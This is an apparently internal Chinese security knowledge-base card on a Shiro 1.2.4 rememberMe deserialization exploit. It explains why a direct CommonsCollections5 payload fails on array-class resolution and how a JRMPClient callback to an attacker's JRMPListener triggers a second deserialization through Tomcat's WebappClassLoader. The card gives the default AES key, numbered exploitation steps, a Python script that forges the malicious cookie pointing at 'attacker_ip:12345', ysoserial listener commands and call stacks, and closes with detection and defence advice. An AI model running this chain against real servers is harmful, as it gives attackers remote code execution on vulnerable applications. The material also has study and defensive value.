---
id: web-java-framework-shiro-rememberme-jrmp-webapp-classloader-bridge
title: Shiro 1.2.4 rememberMe 直接 CC5 数组类解析失败：投递 JRMPClient 回连 JRMPListener，借 RMI LoaderHandler/WebappClassLoader 二次反序列化打通
type: scenario
domain: web
path: web/java/framework/shiro
technique: shiro-rememberme-jrmp-secondary-deser-webapp-classloader
tags:
- java
- shiro
- deserialization
- rememberme
- jrmp
- secondary-deserialization
- classloader
- array-class
- commons-collections
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1003
  verified_at: '2026-11-22T02:09:29+08:00'
  notes: 已对照原文核对；入口链路（rememberMe Cookie→Base64→AES默认密钥→ClassResolvingObjectInputStream→ClassUtils.forName）、直接CC5在[Lorg.apache.commons.collections.Transformer;解析失败的真正原因是ClassLoader可见性而非数组不可加载、JRMPClient外层仅JDK类、第二次反序列化经MarshalInputStream→RMIClassLoader→LoaderHandler→Class.forName(ParallelWebappClassLoader)的栈均有配图佐证；38张图按预算抽读20张关键证据图，其余环境搭建/重复调试截图策略性未读；原文未给受影响版本与CVE，卡片未填，正确；dedup_review对no-array-CC链卡的理由成立；次要瑕疵：变体一节称Shiro<=1.6.0的ClassLoader.loadClass连基本类型数组都解析不了，表述过宽（普通ClassLoader如此，但Tomcat ParallelWebappClassLoader可经Class.forName解析数组），不影响主链；未实际执行PoC
url: /docs/web/java/framework/shiro/web-java-framework-shiro-rememberme-jrmp-webapp-classloader-bridge/
draft: false
kb_aliases:
- Shiro CC5 打不通
- '[Lorg.apache.commons.collections.Transformer; 加载失败'
- Shiro JRMP 二次反序列化
- ClassResolvingObjectInputStream 数组类
- LoaderHandler ParallelWebappClassLoader
- Shiro 1.2.4 JRMP
- Shiro rememberMe 类加载器绕过
---

## 一句话结论

Shiro 1.2.4（≤1.6.0 的 `ClassUtils` 用 `ClassLoader.loadClass`）的 rememberMe 入口经 `ClassResolvingObjectInputStream → ClassUtils.forName` 解析类，直接投 `ysoserial CommonsCollections5` 会在 `[Lorg.apache.commons.collections.Transformer;` 上报 `Unable to load class named` 而失败；改为只投纯 JDK 类型的 JRMPClient 引用（`UnicastRef` 指向攻击者 JRMPListener），受害机反序列化后回连 JRMP 服务的 DGC，第二次反序列化由 `MarshalInputStream.resolveClass → RMIClassLoader → LoaderHandler.loadClass → Class.forName(..., WebappClassLoader)` 完成，WebappClassLoader 能看到 Web 应用里的 commons-collections-3.2.1.jar，数组类解析成功，内层 CC5 链执行命令。

## 原理

- **入口链路**：`CookieRememberMeManager.getRememberedSerializedIdentity` 取 `rememberMe` Cookie → Base64 解码 → `AbstractRememberMeManager.convertBytesToPrincipals` 用硬编码密钥 AES 解密 → `DefaultSerializer.deserialize` 新建 `ClassResolvingObjectInputStream` 并 `readObject()`。
- **失败点**：`ClassResolvingObjectInputStream.resolveClass` 重写为 `ClassUtils.forName(osc.getName())`，依次尝试 `THREAD_CL_ACCESSOR`/`CLASS_CL_ACCESSOR`/`SYSTEM_CL_ACCESSOR` 的 `ClassLoader.loadClass(fqcn)`。CC5 的 `ChainedTransformer.iTransformers` 字段类型是 `Transformer[]`，反序列化必须解析 `[Lorg.apache.commons.collections.Transformer;`，三个 ClassLoader 均失败后抛 `Unable to load class named [...]`。
- **常见解释不准确**：代码审计圈常归因于「`ClassLoader.loadClass` 不支持数组」，但原文在 Tomcat 中实测 `[Ljava.lang.StackTraceElement;` 能加载成功；继续跟进发现 Tomcat `WebappClassLoaderBase.loadClass` 最终调用 `Class.forName(name, false, parent)`——数组名本身可由 `Class.forName` 解析。真正的差别是 **ClassLoader 的可见性/classpath**：失败链路上的 parent `URLClassLoader` 只有 Tomcat lib（`System.getProperty("java.class.path")` 仅 bootstrap.jar/tomcat-juli.jar），不含 Web 应用 `WEB-INF/lib` 下的 commons-collections-3.2.1.jar；给 `URLClassLoader` 显式加上该 jar 后 `Class.forName("[Lorg.apache.commons.collections.Transformer;")` 立即成功。即：同一个数组类名，用哪个 ClassLoader 解析决定成败。
- **JRMP 桥为什么能过第一层**：`ysoserial JRMPClient` 只用 JDK 类（`RemoteObjectInvocationHandler`/`UnicastRef`/`LiveRef`/`TCPEndpoint`），外层流里没有 commons-collections 数组类，Shiro 的类解析不报错。
- **第二次反序列化**：受害机反序列化引用后，`RemoteObject.readObject` → `LiveRef.read` → `DGCClient.registerRefs` → `DGCImpl_Stub.dirty` → `UnicastRef.invoke` → `StreamRemoteCall.executeCall`，在 `ExceptionalReturn` 分支执行 `this.in.readObject()`；`this.in` 是 `ConnectionInputStream`（继承 `MarshalInputStream`），其 `resolveClass` 走 `RMIClassLoader.loadClass` → `LoaderHandler.loadClass` → `Class.forName(name, false, loader)`，此处的 loader 是 `ParallelWebappClassLoader`，可见整个 Web 应用依赖，`[Lorg.apache.commons.collections.Transformer;` 解析成功，内层 CC5 链随即执行。
- **本质**：不是“绕过滤器”，而是把类解析工作从 Shiro 的 ClassUtils 换成 RMI 的 ClassLoader 加载路径，让数组组件类对解析器可见；JRMP 只是把第二段反序列化搬到 RMI 通道。

## 触发条件

- Shiro rememberMe 反序列化入口可用（默认/已知弱密钥；原文用默认 `kPH+bIxk5D2deZiIxcaaaA==`）。
- Web 应用 classpath 有可利用 gadget（原文 commons-collections-3.2.1；Shiro 依赖引入），但直接投递 `Transformer[]` 链在 Shiro 类解析阶段失败（报 `Unable to load class named [[Lorg.apache.commons.collections.Transformer;`）。
- 目标可出网连接攻击者 JRMP 端口，或攻击者能把 JRMPListener 放到目标可达位置。
- 目标 JDK 对 DGC/JRMP 二次反序列化未启用拦截（原文环境 JDK 1.7.0_21；JEP290 之后需另行评估）。
- 原文环境：Shiro 1.2.4（shiro-root-1.2.4 分支）sample web + Tomcat 8.5.56 + JDK 1.7.0_21。

## 利用步骤

1. 确认 rememberMe 入口与密钥（默认密钥或爆破）；先直接投 `ysoserial CommonsCollections5` 加密 Cookie，观察 `Unable to load class named [[Lorg.apache.commons.collections.Transformer;` 报错，确认是类解析/可见性问题。
2. 攻击端起恶意 JRMP 服务端：`java -cp ysoserial-0.0.6-SNAPSHOT-all.jar ysoserial.exploit.JRMPListener 12345 CommonsCollections5 '<command>'`。
3. 生成 JRMPClient 引用：`java -jar ysoserial-0.0.6-SNAPSHOT-all.jar JRMPClient '<attacker_ip>:12345'`，读出其序列化字节。
4. 按 Shiro 格式加密：AES-CBC（密钥 `kPH+bIxk5D2deZiIxcaaaA==`，随机 16 字节 IV 前置），`rememberMe=base64(IV + ciphertext)`。
5. 发送请求带该 Cookie；受害机第一段反序列化 JRMPClient → 回连 JRMPListener → DGC 调用返回/异常携带内层 CC5 → 第二次反序列化执行命令。
6. 验证：JRMPListener 端出现来自目标的连接与 DGC 调用；命令无回显时用写文件或 DNS/HTTP 外带。

## PoC

生成 JRMPClient rememberMe Cookie 的最小 Python（与原文脚本同构）：

```python
import base64, uuid, subprocess
from Crypto.Cipher import AES

key = "kPH+bIxk5D2deZiIxcaaaA=="
popen = subprocess.Popen(['java', '-jar', 'ysoserial-0.0.6-SNAPSHOT-all.jar',
                          'JRMPClient', 'attacker_ip:12345'], stdout=subprocess.PIPE)
body = popen.stdout.read()
BS = AES.block_size
pad = lambda s: s + ((BS - len(s) % BS) * chr(BS - len(s) % BS)).encode()
iv = uuid.uuid4().bytes
ct = AES.new(base64.b64decode(key), AES.MODE_CBC, iv).encrypt(pad(body))
print("rememberMe=" + base64.b64encode(iv + ct).decode())
```

```bash
# 攻击端 JRMP 服务
java -cp ysoserial-0.0.6-SNAPSHOT-all.jar ysoserial.exploit.JRMPListener 12345 CommonsCollections5 'calc'
```

关键调用栈（原文调试，证明第二次反序列化走 WebappClassLoader）：

```text
resolveClass:219, MarshalInputStream (sun.rmi.server)
loadClass:264, RMIClassLoader (java.rmi.server)
loadClassForName:1221, LoaderHandler (sun.rmi.server)
Class.forName("[Lorg.apache.commons.collections.Transformer;", false, ParallelWebappClassLoader)
readObject:373, ObjectInputStream (java.io)
executeCall:245, StreamRemoteCall (sun.rmi.transport)
dirty:-1, DGCImpl_Stub (sun.rmi.transport)
```

## 变体与关联

- 与 [[web-java-framework-shiro-classresolving-inputstream-no-array-cc-chain]] 对比：那张卡解决同一入口的类解析失败，但方式是**改写 gadget 不使用任何数组**（CC6+单 InvokerTransformer+TemplatesImpl），适用于 Shiro ≥1.7.0（`Class.forName` 可解析 `byte[][]`）；本卡适用于 Shiro ≤1.6.0（`ClassLoader.loadClass` 连基本类型数组都解析不了）或数组组件类对解析 ClassLoader 不可见的场景，走 JRMP 二次反序列化。
- 与 [[web-java-deser-resolveclass-urlclassloader-array-class-secondary-bypass]] 对比：同为“数组类解析失败→二次反序列化”，但该卡用 `RMIConnector` 的 `/stub/` 内层流（JDK 原生 OIS 默认类加载）；本卡用 JRMPListener+DGC，且关键点是 `LoaderHandler` 用 **ParallelWebappClassLoader** 解析，能看到 Web 应用依赖。
- 与 [[web-java-deser-jrmpclient-unicastref-jackson1]] 对比：JRMPClient 投递机制相同，但该卡解决入口长度限制/codebase 禁用，本卡解决类加载器可见性；内层 payload 可换任意 WebappClassLoader 可见的链（CC5/CC6/CC11 等）。
- 变体：JRMPListener 可换 java-chains 等实现；内层 gadget 按目标依赖替换；若目标 JDK 受 JEP290 影响导致 DGC 拒绝，需换其他二次反序列化桥（RMIConnector/SignedObject 等）。
- 关联：[[web-java-framework-shiro-550-hardcoded-key-deserialization]]（rememberMe 入口与默认密钥基线）、[[web-java-rmi-dgc-jrmpclient-direct-readobject-rce]]（DGC 反序列化面）。

## 检测与防御

- 检测：`rememberMe` Cookie 异常长；反序列化异常栈出现 `Unable to load class named [[L`/`Unable to load ObjectStreamClass`（探测或失败特征）；Web 进程向非常规端口发起 RMI/JRMP 连接（DGC dirty 调用）；JRMPListener 侧出现 DGC 调用与 `ExceptionalReturn`。
- 防御：升级 Shiro 并配置强随机 rememberMe 密钥（或关闭 rememberMe）；JEP290 `ObjectInputFilter` + `setSerialFilterFactory` 让二次反序列化流也继承全局白名单；限制服务器出站访问（尤其非业务 RMI 端口）；移除不必要的 commons-collections 依赖；不要依赖自定义 ClassUtils 作为安全边界。
